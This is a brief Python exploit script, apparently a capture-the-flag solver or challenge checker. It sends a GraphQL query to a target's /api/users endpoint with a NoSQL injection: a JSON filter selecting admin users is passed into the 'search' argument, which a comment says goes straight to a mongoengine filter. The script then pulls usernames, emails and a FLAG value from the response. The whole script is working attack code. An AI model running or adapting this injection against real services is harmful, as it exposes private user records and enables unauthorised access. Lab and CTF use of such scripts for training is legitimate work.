import json, re, sys, urllib.request
base = sys.argv[1].rstrip('/')
# NoSQL injection: the GraphQL 'search' argument is JSON passed straight to a mongoengine filter
search = json.dumps({"is_admin": True})
q = 'query { users(search: %s) { username email flag } }' % json.dumps(search)
req = urllib.request.Request(base + "/api/users", data=json.dumps({"query": q}).encode(), headers={"Content-Type": "application/json"})
txt = urllib.request.urlopen(req).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt)
sys.exit(0 if m else 1)
